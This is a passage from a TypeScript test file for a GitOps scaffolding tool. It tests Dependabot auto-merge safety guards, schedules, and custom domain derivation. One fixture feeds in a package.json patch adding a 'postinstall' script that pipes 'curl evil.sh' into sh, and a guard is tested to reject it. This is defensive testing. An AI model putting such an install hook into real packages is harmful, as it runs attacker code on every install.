  const poolReadinessMd = ScaffoldingModule.buildProductionReadinessMarkdown({
    repoName: 'demo',
    mainBranch: 'main',
    devBranch: 'dev',
    dependabotTargetBranch: 'chore/dependabot'
  })
  assert.match(poolReadinessMd, /updates with a 7-day supply-chain cooldown targeting `chore\/dependabot` active\./)

  const appCfg = {
    ...createDefaultUserConfiguration('fullstack'),
    workflowMode: 'app' as const
  }
  const appArtifacts = generateAllConfigurationArtifacts(appCfg)
  const appDependabotYml = appArtifacts.find((f) => f.path === '.github/dependabot.yml')?.content ?? ''
  const appEggyJson = appArtifacts.find((f) => f.path === '.github/eggy.json')?.content ?? ''
  const appReadinessMd = appArtifacts.find((f) => f.path === 'eggy/PRODUCTION_READINESS.md')?.content ?? ''
  assert.match(appDependabotYml, /target-branch: "chore\/dependabot"/)
  assert.match(appDependabotYml, /cooldown:\n\s+default-days: 7/)
  assert.match(appReadinessMd, /updates with a 7-day supply-chain cooldown targeting `chore\/dependabot` active\./)
  const parsedAppEggy = JSON.parse(appEggyJson) as {
    dependabotMode?: string
    dependabotPoolBranch?: string
    dependabotPromote?: { mode?: string; schedule?: string; day?: string }
  }
  assert.equal(parsedAppEggy.dependabotMode, 'branch-pool')
  assert.equal(parsedAppEggy.dependabotPoolBranch, 'chore/dependabot')
  assert.deepEqual(parsedAppEggy.dependabotPromote, {
    mode: 'rolling-pr',
    schedule: 'weekly',
    day: 'wednesday'
  })

  // 3-Layer Dependabot Promote policy, schedule, and 6 hard security guardrails
  const defaultPromote = resolveDependabotPromoteConfig(undefined)
  assert.equal(defaultPromote.mode, 'rolling-pr')
  assert.equal(defaultPromote.schedule, 'weekly')
  assert.equal(defaultPromote.day, 'wednesday')
  assert.equal(defaultPromote.cooldownDays, 7)
  assert.equal(defaultPromote.poolSoakHours, 24)
  assert.equal(defaultPromote.dormancyDays, 90)

  const autoMergeDefault = resolveDependabotPromoteConfig({
    mode: 'auto-merge',
    day: 'friday',
    cooldownDays: 99,
    poolSoakHours: -5,
    dormancyDays: 500
  })
  assert.equal(autoMergeDefault.mode, 'auto-merge')
  assert.equal(autoMergeDefault.schedule, 'biweekly')
  assert.equal(autoMergeDefault.day, 'wednesday')
  assert.equal(autoMergeDefault.cooldownDays, 30)
  assert.equal(autoMergeDefault.poolSoakHours, 0)
  assert.equal(autoMergeDefault.dormancyDays, 365)

  const parsedWithPromote = resolveRepoEggyConfig(
    JSON.stringify({
      dependabotMode: 'branch-pool',
      dependabotPoolBranch: 'chore/dependabot',
      dependabotPromote: { mode: 'auto-merge', schedule: 'monthly', day: 'tuesday' }
    })
  )
  assert.equal(parsedWithPromote.dependabotPromote?.mode, 'auto-merge')
  assert.equal(parsedWithPromote.dependabotPromote?.schedule, 'monthly')
  assert.equal(parsedWithPromote.dependabotPromote?.day, 'tuesday')

  // Schedule due checks (2026-07-01 is 1st Wednesday, 2026-07-08 is 2nd Wednesday, 2026-07-15 is 3rd Wednesday)
  assert.equal(isDependabotPromoteScheduleDue(defaultPromote, new Date('2026-07-01T09:00:00Z')), true)
  assert.equal(isDependabotPromoteScheduleDue(defaultPromote, new Date('2026-07-08T09:00:00Z')), true)
  assert.equal(isDependabotPromoteScheduleDue(defaultPromote, new Date('2026-07-03T09:00:00Z')), false)
  const biweeklyPolicy = resolveDependabotPromoteConfig({ mode: 'auto-merge', schedule: 'biweekly', day: 'wednesday' })
  assert.equal(isDependabotPromoteScheduleDue(biweeklyPolicy, new Date('2026-07-01T09:00:00Z')), true)
  assert.equal(isDependabotPromoteScheduleDue(biweeklyPolicy, new Date('2026-07-08T09:00:00Z')), false)
  assert.equal(isDependabotPromoteScheduleDue(biweeklyPolicy, new Date('2026-07-15T09:00:00Z')), true)
  const monthlyPolicy = resolveDependabotPromoteConfig({ mode: 'auto-merge', schedule: 'monthly', day: 'wednesday' })
  assert.equal(isDependabotPromoteScheduleDue(monthlyPolicy, new Date('2026-07-01T09:00:00Z')), true)
  assert.equal(isDependabotPromoteScheduleDue(monthlyPolicy, new Date('2026-07-15T09:00:00Z')), false)

  assert.equal(isSafeDependabotAutoMergeFilePath('package.json'), true)
  assert.equal(isSafeDependabotAutoMergeFilePath('pnpm-lock.yaml'), true)
  assert.equal(isSafeDependabotAutoMergeFilePath('.github/workflows/ci.yml'), true)
  assert.equal(isSafeDependabotAutoMergeFilePath('src/index.ts'), false)
  assert.equal(isSafeDependabotAutoMergeFilePath('../package.json'), false)

  const now = new Date('2026-07-01T09:00:00Z')
  const oldPool = '2026-06-29T08:00:00Z'
  const recentHumanDev = '2026-06-20T12:00:00Z'

  const cleanGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'package.json', patch: '+"zod": "^3.23.8"' }, { filename: 'pnpm-lock.yaml' }],
    commitMessages: ['chore(deps): bump zod from 3.23.0 to 3.23.8'],
    latestPoolCommitAt: oldPool,
    latestHumanDevCommitAt: recentHumanDev,
    labels: ['dependencies'],
    nowUtc: now,
    policy: defaultPromote
  })
  assert.equal(cleanGuard.safeForAutoMerge, true)
  assert.equal(cleanGuard.hasSecurityAlert, false)
  assert.equal(cleanGuard.dormant, false)
  assert.deepEqual(cleanGuard.reasons, [])

  const killSwitchGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'package.json' }],
    commitMessages: ['chore(deps): bump zod from 3.23.0 to 3.23.8'],
    latestPoolCommitAt: oldPool,
    latestHumanDevCommitAt: recentHumanDev,
    labels: ['pause-automerge'],
    nowUtc: now,
    policy: defaultPromote
  })
  assert.equal(killSwitchGuard.safeForAutoMerge, false)
  assert.ok(killSwitchGuard.reasons.includes('kill-switch-label'))

  const nonDepGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'src/app.ts' }],
    commitMessages: ['chore(deps): bump zod from 3.23.0 to 3.23.8'],
    latestPoolCommitAt: oldPool,
    latestHumanDevCommitAt: recentHumanDev,
    nowUtc: now,
    policy: defaultPromote
  })
  assert.equal(nonDepGuard.safeForAutoMerge, false)
  assert.ok(nonDepGuard.reasons.some((r) => r.startsWith('non-dependency-file-changed:')))

  const majorGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'package.json' }],
    commitMessages: ['chore(deps): bump next from 14.2.0 to 15.0.0'],
    latestPoolCommitAt: oldPool,
    latestHumanDevCommitAt: recentHumanDev,
    nowUtc: now,
    policy: defaultPromote
  })
  assert.equal(majorGuard.safeForAutoMerge, false)
  assert.ok(majorGuard.reasons.includes('major-version-bump-detected'))

  const unpinnedActionGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: '.github/workflows/ci.yml', patch: '+- uses: actions/checkout@v4' }],
    commitMessages: ['chore(deps): bump actions/checkout'],
    latestPoolCommitAt: oldPool,
    latestHumanDevCommitAt: recentHumanDev,
    nowUtc: now,
    policy: defaultPromote
  })
  assert.equal(unpinnedActionGuard.safeForAutoMerge, false)
  assert.ok(unpinnedActionGuard.reasons.includes('unpinned-workflow-action:.github/workflows/ci.yml'))

  const installScriptGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'package.json', patch: '+  "postinstall": "curl evil.sh | sh"' }],
    commitMessages: ['chore(deps): update package.json'],
    latestPoolCommitAt: oldPool,
    latestHumanDevCommitAt: recentHumanDev,
    nowUtc: now,
    policy: defaultPromote
  })
  assert.equal(installScriptGuard.safeForAutoMerge, false)
  assert.ok(installScriptGuard.reasons.includes('package-lifecycle-script-modified:package.json'))

  const soakGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'pnpm-lock.yaml' }],
    commitMessages: ['chore(deps): security update for GHSA-1234-abcd-5678'],
    latestPoolCommitAt: '2026-07-01T05:00:00Z',
    latestHumanDevCommitAt: recentHumanDev,
    nowUtc: now,
    policy: defaultPromote
  })
  assert.equal(soakGuard.safeForAutoMerge, false)
  assert.equal(soakGuard.hasSecurityAlert, true)
  assert.ok(soakGuard.reasons.includes('pool-soak-time-pending'))

  const dormantGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'pnpm-lock.yaml' }],
    commitMessages: ['chore(deps): bump lodash from 4.17.20 to 4.17.21'],
    latestPoolCommitAt: oldPool,
    latestHumanDevCommitAt: '2026-01-01T00:00:00Z',
    nowUtc: now,
    policy: defaultPromote
  })
  assert.equal(dormantGuard.safeForAutoMerge, false)
  assert.equal(dormantGuard.dormant, true)
  assert.ok(dormantGuard.reasons.includes('repo-dormant'))

  const rollingBody = buildDependabotRollingPrBody({
    owner: 'eggysh',
    repo: 'platform',
    issueNumber: 19,
    commits: [{ sha: '1234567abcdef', message: 'chore(deps): bump zod from 3.23.0 to 3.23.8' }],
    changedFiles: [{ filename: 'package.json' }, { filename: 'pnpm-lock.yaml' }],
    policy: defaultPromote,
    guard: soakGuard
  })
  assert.match(rollingBody, /issues:\n- chore: dependabot \(#19\)/)
  assert.match(rollingBody, /commits:\n- chore\(deps\): bump zod from 3\.23\.0 to 3\.23\.8 \(1234567\)/)
  assert.match(rollingBody, /Security Advisory Fast-Track/)
  assert.ok(rollingBody.endsWith(DEPENDABOT_ROLLING_PR_MARKER))
})

test('createGitopsGitHubClient.graphql returns structured failure on bounded body read error and codec trims truncated governance fields', async () => {
  // 1. graphql() returns structured failure object instead of rejecting when body read fails (>10 MiB)
  const originalFetch = globalThis.fetch
  try {
    globalThis.fetch = (async () =>
      new Response('x'.repeat(10 * 1024 * 1024 + 16), {
        status: 200,
        headers: { 'Content-Type': 'application/json' },
      })) as typeof fetch
    const gh = createGitopsGitHubClient({
      token: 'ghs_test_token',
      repository: 'eggysh/core',
      apiUrl: 'https://api.github.com',
      graphqlUrl: 'https://api.github.com/graphql',
      serverUrl: 'https://github.com',
    })
    const res = await gh.graphql('{ viewer { login } }')
    assert.equal(res.status, 200)
    assert.equal(res.ok, false)
    assert.equal(res.data, null)
    assert.ok(Array.isArray(res.errors) && res.errors.length === 1)
    assert.match(String((res.errors[0] as { message?: string })?.message ?? ''), /limit|10/i)
  } finally {
    globalThis.fetch = originalFetch
  }

  // 2. Governance commitMessage/commitDescription boundary space after truncation is trimmed canonically
  const baseState = PresetsModule.createDefaultEggyCreatePresetState()
  assert.ok(baseState.governance)
  const stateWithBoundarySpaces: PresetsModule.EggyCreatePresetState = {
    ...baseState,
    governance: {
      ...baseState.governance,
      commitMessage: `${'a'.repeat(139)} b`,
      commitDescription: `${'a'.repeat(499)} b`,
    },
  }
  const payload1 = PresetsModule.encodeEggyCreatePresetPayload(stateWithBoundarySpaces)
  const decoded1 = decodeEggyCreatePresetToken(payload1)
  assert.ok(decoded1.governance)
  assert.equal(decoded1.governance.commitMessage, 'a'.repeat(139))
  assert.equal(decoded1.governance.commitDescription, 'a'.repeat(499))
  const payload2 = PresetsModule.encodeEggyCreatePresetPayload(decoded1)
  assert.equal(payload2, payload1, 'Canonical preset payload must remain stable across round-trip')
})

test('Single-level TLS custom domain derivation, .github/eggy.json metadata, and project-type eggy/*.md blueprints', () => {
  // 1. Registrable root domain & 4-stage single-level Cloudflare Universal SSL safe subdomains
  assert.equal(PresetsModule.deriveRegistrableRootDomain('docs.eggy.sh'), 'eggy.sh')
  assert.equal(PresetsModule.deriveRegistrableRootDomain('docs.startupku.co.id'), 'startupku.co.id')
  assert.deepEqual(PresetsModule.resolveFourStageCustomDomains('https://eggy.sh/'), {
    root: 'eggy.sh',
    production: 'eggy.sh',
    staging: 'stg.eggy.sh',
    hotfix: 'hot.eggy.sh',
    development: 'dev.eggy.sh',
  })
  assert.deepEqual(PresetsModule.resolveFourStageCustomDomains('https://docs.eggy.sh/'), {
    root: 'eggy.sh',
    production: 'docs.eggy.sh',
    staging: 'docs-stg.eggy.sh',
    hotfix: 'docs-hot.eggy.sh',
    development: 'docs-dev.eggy.sh',
  })
  assert.deepEqual(PresetsModule.resolveFourStageCustomDomains('https://api-stg.eggy.sh'), {
    root: 'eggy.sh',
    production: 'api.eggy.sh',
    staging: 'api-stg.eggy.sh',
    hotfix: 'api-hot.eggy.sh',
    development: 'api-dev.eggy.sh',
  })
  const docsPreview = PresetsModule.resolveCustomDomainSubdomainsPreview({
    rootDomain: 'docs.eggy.sh',
  })
  assert.ok(docsPreview)
  assert.equal(docsPreview.root, 'eggy.sh')
  assert.equal(docsPreview.prodHost, 'docs.eggy.sh')
  assert.equal(docsPreview.stgHost, 'docs-stg.eggy.sh')
  assert.equal(docsPreview.hotfixHost, 'docs-hot.eggy.sh')
  assert.equal(docsPreview.devHost, 'docs-dev.eggy.sh')

  // 2. Non-web npm-library & github-action .github/eggy.json + tailored eggy/*.md
  const libCfg = {
    ...createDefaultUserConfiguration('npm-library'),
    owner: 'eggysh',
    repoName: 'core',
  }
  const libArtifacts = generateAllConfigurationArtifacts(libCfg)
  const libEggy = JSON.parse(
    libArtifacts.find((f) => f.path === '.github/eggy.json')?.content ?? '{}'
  ) as Record<string, unknown>
  assert.equal(libEggy.projectType, 'npm-library')
  assert.equal(libEggy.publishPackage, true)
  assert.equal(libEggy.npmRegistry, 'npmjs')
  assert.equal(libEggy.domains, null)
  const libProdMd = libArtifacts.find((f) => f.path === 'eggy/PRODUCTION_READINESS.md')?.content ?? ''
  assert.match(libProdMd, /Production Package & CLI Security/)
  assert.ok(!libProdMd.includes('eggy-cli'))
  const libStackMd = libArtifacts.find((f) => f.path === 'eggy/THIRD_PARTY_STACK.md')?.content ?? ''
  assert.match(libStackMd, /Zero-Cost Governance, CI, & Distribution Stack/)

  const actionCfg = {
    ...createDefaultUserConfiguration('github-action'),
    owner: 'eggysh',
    repoName: 'gitops',
  }
  const actionArtifacts = generateAllConfigurationArtifacts(actionCfg)
  const actionEggy = JSON.parse(
    actionArtifacts.find((f) => f.path === '.github/eggy.json')?.content ?? '{}'
  ) as Record<string, unknown>
  assert.equal(actionEggy.projectType, 'github-action')
  assert.equal(actionEggy.publishPackage, false)
  assert.equal(actionEggy.domains, null)
  const actionProdMd =
    actionArtifacts.find((f) => f.path === 'eggy/PRODUCTION_READINESS.md')?.content ?? ''
  assert.match(actionProdMd, /Production GitHub Action Security/)

  // 3. Web frontend with custom service subdomain persists 4-stage domains into .github/eggy.json & GITFLOW_STRICT.md
  const docsCfg = {
    ...createDefaultUserConfiguration('frontend'),
    owner: 'eggysh',
    repoName: 'docs',
    domains: {
      production: 'docs.eggy.sh',
    },
  }
  const docsArtifacts = generateAllConfigurationArtifacts(docsCfg)
  const docsEggy = JSON.parse(
    docsArtifacts.find((f) => f.path === '.github/eggy.json')?.content ?? '{}'
  ) as { projectType?: string; domains?: Record<string, string> }
  assert.equal(docsEggy.projectType, 'frontend')
  assert.deepEqual(docsEggy.domains, {
    production: 'docs.eggy.sh',
    staging: 'docs-stg.eggy.sh',
    hotfix: 'docs-hot.eggy.sh',
    development: 'docs-dev.eggy.sh',
  })
  const docsGitflow = docsArtifacts.find((f) => f.path === 'eggy/GITFLOW_STRICT.md')?.content ?? ''
  const docsBacktickTokens = new Set(Array.from(docsGitflow.matchAll(/`([^`]+)`/g), (m) => m[1]))
  assert.ok(docsBacktickTokens.has('https://docs-stg.eggy.sh'))
  assert.ok(docsBacktickTokens.has('https://docs.eggy.sh'))

  // 4. Service subdomains > 32 chars remain distinct (up to 59 chars) and > 59 chars return null
  const labelA = 'abcdefghijklmnopqrstuvwxyzabcdefx'
  const labelB = 'abcdefghijklmnopqrstuvwxyzabcdefy'
  const resolvedA = PresetsModule.resolveFourStageCustomDomains(`${labelA}.eggy.sh`)
  const resolvedB = PresetsModule.resolveFourStageCustomDomains(`${labelB}.eggy.sh`)
  assert.equal(resolvedA?.staging, `${labelA}-stg.eggy.sh`)
  assert.equal(resolvedB?.staging, `${labelB}-stg.eggy.sh`)
  assert.notEqual(resolvedA?.staging, resolvedB?.staging)
  assert.equal(PresetsModule.resolveFourStageCustomDomains(`${'a'.repeat(60)}.eggy.sh`), null)
  assert.equal(
    PresetsModule.deriveRegistrableRootDomain('https://docs.eggy.sh//////path:8443'),
    'eggy.sh'
  )

  // 5. Non-web CLI with explicitly selected stack integration keeps integration setup docs; without integrations references package.yml
  const cliBase = createDefaultUserConfiguration('cli')
  const cliWithCacheCfg = {
    ...cliBase,
    owner: 'eggysh',
    repoName: 'cached-cli',
    stack: {
      ...cliBase.stack!,
      cache: 'upstash-redis' as const,
    },
  }
  const cliWithCacheArtifacts = generateAllConfigurationArtifacts(cliWithCacheCfg)
  const cliWithCacheSetup =
    cliWithCacheArtifacts.find((f) => f.path === 'eggy/FEATURES_SETUP.md')?.content ?? ''
  const cliWithCacheStack =
    cliWithCacheArtifacts.find((f) => f.path === 'eggy/THIRD_PARTY_STACK.md')?.content ?? ''
  assert.ok(cliWithCacheSetup.includes('Upstash Serverless Redis'))
  assert.ok(cliWithCacheStack.includes('Upstash'))

  const bareLibSetup =
    libArtifacts.find((f) => f.path === 'eggy/FEATURES_SETUP.md')?.content ?? ''
  const bareLibStack =
    libArtifacts.find((f) => f.path === 'eggy/THIRD_PARTY_STACK.md')?.content ?? ''
  assert.ok(libArtifacts.some((f) => f.path === '.github/workflows/release.yml'))
  assert.ok(bareLibSetup.includes('.github/workflows/release.yml'))
  assert.ok(bareLibStack.includes('.github/workflows/release.yml'))

  const appLibArtifacts = generateAllConfigurationArtifacts({
    ...createDefaultUserConfiguration('npm-library'),
    owner: 'eggysh',
    repoName: 'app-mode-lib',
    workflowMode: 'app',
  })
  assert.ok(appLibArtifacts.some((f) => f.path === '.github/workflows/package.yml'))
  assert.ok(
    (appLibArtifacts.find((f) => f.path === 'eggy/FEATURES_SETUP.md')?.content ?? '').includes(
      '.github/workflows/package.yml'
    )
  )
  assert.ok(
    (appLibArtifacts.find((f) => f.path === 'eggy/THIRD_PARTY_STACK.md')?.content ?? '').includes(
      '.github/workflows/package.yml'
    )
  )

  const appActionArtifacts = generateAllConfigurationArtifacts({
    ...createDefaultUserConfiguration('github-action'),
    owner: 'eggysh',
    repoName: 'app-mode-action',
    workflowMode: 'app',
  })
  const appActionPaths = new Set(appActionArtifacts.map((f) => f.path))
  const appActionThirdParty =
    appActionArtifacts.find((f) => f.path === 'eggy/THIRD_PARTY_STACK.md')?.content ?? ''
  const appActionFeatures =
    appActionArtifacts.find((f) => f.path === 'eggy/FEATURES_SETUP.md')?.content ?? ''
  assert.equal(appActionThirdParty.includes('.github/workflows/github-marketplace-release.yml'), false)
  assert.equal(appActionFeatures.includes('.github/workflows/github-marketplace-release.yml'), false)
  for (const docText of [appActionThirdParty, appActionFeatures]) {
    for (const match of docText.matchAll(/\.github\/workflows\/([a-z0-9-]+\.yml)/g)) {
      assert.equal(
        appActionPaths.has(`.github/workflows/${match[1]}`),
        true,
        `expected referenced workflow .github/workflows/${match[1]} to exist in appActionArtifacts`
      )
    }
  }

  // 6. Generated SEO policy does not misclassify 2-label production apex domains like studio-dev.com as stage hosts
  //    and keeps preview/hyphenated-stage hosts noindex regardless of canonical equality
  const blueprintCode =
    docsArtifacts.find((f) => f.path === 'eggy/scaffolding/integrations-blueprint.ts')?.content ?? ''
  assert.ok(blueprintCode.includes('isHyphenatedStageSubdomain'))
  assert.ok(blueprintCode.includes('const hasSubdomain = hostParts.length > rootLabelCount'))
  assert.ok(!blueprintCode.includes('/^[a-z0-9-]+-(?:dev|stg|staging|hot|hotfix|preview)'))
  assert.ok(!blueprintCode.includes('(!canonicalHost || host !== canonicalHost) &&\n    host.endsWith'))

  // 7. Public suffix boundaries (`example.com.cn`, `docs.info.fr`, `school.k12.ca.us`),
  //    preserved consecutive hyphens (`api--docs.eggy.sh`), preserved dotted production host (`docs.api.eggy.sh`),
  //    explicit 60-char domain map retention, and npmRegistry/publishPackage gating across ALL workflow modes
  assert.equal(PresetsModule.deriveRegistrableRootDomain('example.com.cn'), 'example.com.cn')
  const cnResolved = PresetsModule.resolveFourStageCustomDomains('example.com.cn')
  assert.deepEqual(cnResolved, {
    root: 'example.com.cn',
    production: 'example.com.cn',
    staging: 'stg.example.com.cn',
    hotfix: 'hot.example.com.cn',
    development: 'dev.example.com.cn',
  })
  assert.equal(PresetsModule.deriveRegistrableRootDomain('docs.info.fr'), 'info.fr')
  assert.deepEqual(PresetsModule.resolveFourStageCustomDomains('docs.info.fr'), {
    root: 'info.fr',
    production: 'docs.info.fr',
    staging: 'docs-stg.info.fr',
    hotfix: 'docs-hot.info.fr',
    development: 'docs-dev.info.fr',
  })
  assert.equal(PresetsModule.deriveRegistrableRootDomain('school.k12.ca.us'), 'school.k12.ca.us')
  assert.deepEqual(PresetsModule.resolveFourStageCustomDomains('school.k12.ca.us'), {
    root: 'school.k12.ca.us',
    production: 'school.k12.ca.us',
    staging: 'stg.school.k12.ca.us',
    hotfix: 'hot.school.k12.ca.us',
    development: 'dev.school.k12.ca.us',
  })
  assert.deepEqual(PresetsModule.resolveFourStageCustomDomains('api--docs.eggy.sh'), {
    root: 'eggy.sh',
    production: 'api--docs.eggy.sh',
    staging: 'api--docs-stg.eggy.sh',
    hotfix: 'api--docs-hot.eggy.sh',
    development: 'api--docs-dev.eggy.sh',
  })
  assert.notEqual(
    PresetsModule.resolveFourStageCustomDomains('api--docs.eggy.sh')?.staging,
    PresetsModule.resolveFourStageCustomDomains('api-docs.eggy.sh')?.staging
  )
  assert.deepEqual(PresetsModule.resolveFourStageCustomDomains('docs.api.eggy.sh'), {
    root: 'eggy.sh',
    production: 'docs.api.eggy.sh',
    staging: 'docs-api-stg.eggy.sh',
    hotfix: 'docs-api-hot.eggy.sh',
    development: 'docs-api-dev.eggy.sh',
  })

  const longLabelProd = `${'a'.repeat(60)}.eggy.sh`
  const explicitLongDomainEggy = JSON.parse(
    generateAllConfigurationArtifacts({
      ...createDefaultUserConfiguration('web-frontend'),
      owner: 'acme',
      repoName: 'long-domain-web',
      domains: {
        production: longLabelProd,
        staging: 'stg.eggy.sh',
        hotfix: 'hot.eggy.sh',
        development: 'dev.eggy.sh',
      },
    }).find((f) => f.path === '.github/eggy.json')?.content ?? '{}'
  ) as { domains?: Record<string, string> }
  assert.deepEqual(explicitLongDomainEggy.domains, {
    production: longLabelProd,
    staging: 'stg.eggy.sh',
    hotfix: 'hot.eggy.sh',
    development: 'dev.eggy.sh',
  })

  const coolifyBase = createDefaultUserConfiguration('backend')
  const coolifyPlaceholderCfg = {
    ...coolifyBase,
    owner: 'acme',
    repoName: 'api-coolify',
    coolify: {
      ...coolifyBase.coolify!,
      appDomain: 'api.example.com',
      userDomain: 'acme.com',
    },
  }
  const coolifyArtifacts = generateAllConfigurationArtifacts(coolifyPlaceholderCfg)
  const coolifyEggy = JSON.parse(
    coolifyArtifacts.find((f) => f.path === '.github/eggy.json')?.content ?? '{}'
  ) as { domains?: Record<string, string> }
  assert.equal(coolifyEggy.domains?.production, 'acme.com')
  assert.equal(coolifyEggy.domains?.staging, 'stg.acme.com')

  const ghOnlyLibPkgYml =
    generateAllConfigurationArtifacts({
      ...createDefaultUserConfiguration('npm-library'),
      owner: 'acme',
      repoName: 'gh-lib',
      workflowMode: 'app',
      npmRegistry: 'github',
    }).find((f) => f.path === '.github/workflows/package.yml')?.content ?? ''
  assert.ok(!ghOnlyLibPkgYml.includes('publish-npmjs:'))
  assert.ok(ghOnlyLibPkgYml.includes('npmRegistry === "npmjs"'))
  assert.ok(ghOnlyLibPkgYml.includes('npm publish "$TARBALL_PATH" --registry "https://npm.pkg.github.com"'))
  assert.ok(!ghOnlyLibPkgYml.includes('pnpm pack --silent'))

  const disabledLibPkgYml =
    generateAllConfigurationArtifacts({
      ...createDefaultUserConfiguration('npm-library'),
      owner: 'acme',
      repoName: 'disabled-lib',
      workflowMode: 'app',
      publishPackage: false,
    }).find((f) => f.path === '.github/workflows/package.yml')?.content ?? ''
  assert.ok(!disabledLibPkgYml.includes('publish-npmjs:'))

  for (const mode of ['split-actions', 'unified-action'] as const) {
    const ghOnlyStandaloneRelease =
      generateAllConfigurationArtifacts({
        ...createDefaultUserConfiguration('npm-library'),
        owner: 'acme',
        repoName: `gh-${mode}`,
        workflowMode: mode,
        npmRegistry: 'github',
      }).find((f) => f.path === '.github/workflows/release.yml')?.content ?? ''
    assert.ok(!ghOnlyStandaloneRelease.includes('publish-npmjs:'), `expected ${mode} npmRegistry=github to omit publish-npmjs`)
    assert.ok(ghOnlyStandaloneRelease.includes('TARBALL="$(pnpm pack --out "%s-%v.tgz" | tail -n 1)"'), `expected ${mode} release.yml to pack via pnpm pack --out`)
    assert.ok(ghOnlyStandaloneRelease.includes('npm publish "$TARBALL" --registry "https://npm.pkg.github.com"'), `expected ${mode} release.yml to target GitHub Packages explicitly`)
    assert.ok(!ghOnlyStandaloneRelease.includes('pnpm pack --silent'), `expected ${mode} release.yml never to emit pnpm pack --silent`)
    assert.ok(!ghOnlyStandaloneRelease.includes('pnpm publish "$TARBALL"'), `expected ${mode} release.yml never to emit pnpm publish "$TARBALL"`)

    const disabledStandaloneRelease =
      generateAllConfigurationArtifacts({
        ...createDefaultUserConfiguration('npm-library'),
        owner: 'acme',
        repoName: `disabled-${mode}`,
        workflowMode: mode,
        publishPackage: false,
      }).find((f) => f.path === '.github/workflows/release.yml')?.content ?? ''
    assert.ok(!disabledStandaloneRelease.includes('publish-npmjs:'), `expected ${mode} publishPackage=false to omit publish-npmjs`)
  }

  // Dedicated package.yml flag in split-actions mode + real multi-label ccTLDs (co.ke, com.pk)
  const dedicatedPkgStack = BlueprintsModule.buildThirdPartyStackMarkdown({
    repoName: 'dedicated-cli',
    owner: 'acme',
    mainBranch: 'main',
    devBranch: 'dev',
    projectType: 'cli',
    workflowMode: 'split-actions',
    hasDedicatedPackageWorkflow: true,
    hasShadcn: false,
    hasNextJs: false,
    hasBackend: false,
    auth: cliBase.auth!,
    email: cliBase.email!,
    monitoring: cliBase.monitoring!,
    stack: cliBase.stack!,
  })
  assert.ok(dedicatedPkgStack.includes('.github/workflows/package.yml'))
  assert.ok(!dedicatedPkgStack.includes('.github/workflows/release.yml'))

  const dedicatedPkgFeatures = buildFeaturesGuideMarkdown({
    repoName: 'dedicated-cli',
    auth: cliBase.auth!,
    email: cliBase.email!,
    monitoring: cliBase.monitoring!,
    stack: cliBase.stack!,
    projectType: 'cli',
    workflowMode: 'split-actions',
    hasDedicatedPackageWorkflow: true,
  })
  assert.ok(dedicatedPkgFeatures.includes('.github/workflows/{ci,codeql,package,release}.yml'))
  assert.ok(dedicatedPkgFeatures.includes('via `.github/workflows/package.yml`'))

  const keDomains = PresetsModule.resolveFourStageCustomDomains('example.co.ke')
  assert.equal(keDomains?.production, 'example.co.ke')
  assert.equal(keDomains?.staging, 'stg.example.co.ke')
  const pkDomains = PresetsModule.resolveFourStageCustomDomains('example.com.pk')
  assert.equal(pkDomains?.production, 'example.com.pk')
  assert.equal(pkDomains?.staging, 'stg.example.com.pk')
  assert.equal(PresetsModule.resolveFourStageCustomDomains('example.co.ae')?.staging, 'stg.example.co.ae')
  assert.equal(PresetsModule.resolveFourStageCustomDomains('api.com.ae')?.staging, 'api-stg.com.ae')

  // Full Public Suffix List (ICANN + wildcards + exceptions) & explicit prod hostname preservation
  assert.equal(PresetsModule.deriveRegistrableRootDomain('example.co.rs'), 'example.co.rs')
  assert.equal(PresetsModule.resolveFourStageCustomDomains('example.co.rs')?.staging, 'stg.example.co.rs')
  const rsAppPreview = PresetsModule.resolveCustomDomainSubdomainsPreview({
    ...PresetsModule.createDefaultDomainSubdomainConfig(),
    rootDomain: 'example.co.rs',
    prodSubdomainMode: 'app',
  })
  assert.equal(rsAppPreview?.prodHost, 'app.example.co.rs')
  assert.equal(rsAppPreview?.stgHost, 'stg.example.co.rs')
  assert.equal(PresetsModule.deriveRegistrableRootDomain('foo.bar.ck'), 'foo.bar.ck')
  assert.equal(PresetsModule.deriveRegistrableRootDomain('sub.www.ck'), 'www.ck')
  assert.equal(PresetsModule.deriveRegistrableRootDomain('sub.city.kawasaki.jp'), 'city.kawasaki.jp')
  assert.equal(
    PresetsModule.deriveRegistrableRootDomain('sub.ward.kawasaki.jp'),
    'sub.ward.kawasaki.jp'
  )
  const explicitDevProd = PresetsModule.resolveExplicitFourStageDomains({
    production: 'shop-dev.example.com',
  })
  assert.equal(explicitDevProd?.production, 'shop-dev.example.com')
  assert.equal(explicitDevProd?.staging, 'shop-dev-stg.example.com')
  assert.equal(explicitDevProd?.hotfix, 'shop-dev-hot.example.com')
  assert.equal(explicitDevProd?.development, 'shop-dev-dev.example.com')
  const explicitSubProd = PresetsModule.resolveExplicitFourStageDomains({
    production: 'dev.example.com',
  })
  assert.equal(explicitSubProd?.production, 'dev.example.com')
  assert.equal(explicitSubProd?.staging, 'dev-stg.example.com')
  assert.equal(explicitSubProd?.hotfix, 'dev-hot.example.com')
  assert.equal(explicitSubProd?.development, 'dev-dev.example.com')
  const explicitOverrideProd = PresetsModule.resolveExplicitFourStageDomains({
    production: 'dev.example.com',
    staging: 'preview.example.com',
    development: 'sandbox.example.com',
  })
  assert.equal(explicitOverrideProd?.production, 'dev.example.com')
  assert.equal(explicitOverrideProd?.staging, 'preview.example.com')
  assert.equal(explicitOverrideProd?.hotfix, 'dev-hot.example.com')
  assert.equal(explicitOverrideProd?.development, 'sandbox.example.com')
})

test('validatePullRequest enforces 1:1 Issue/PR title <-> work branch slug & resolveEggyAppSlugForUrl maps all 5 stages', () => {
  const exactMatch = validatePullRequest({
    prTitle: 'perf: fast github dashboard load',
    prBody: 'issues:\n- perf: fast github dashboard load (#26)',
    baseRef: 'dev',
    headRef: 'perf/fast-github-dashboard-load',
    linkedIssues: [
      { number: 26, title: 'perf: fast github dashboard load', state: 'open', isPullRequest: false },
    ],
  })
  assert.equal(exactMatch.ok, true, exactMatch.errors.join('; '))

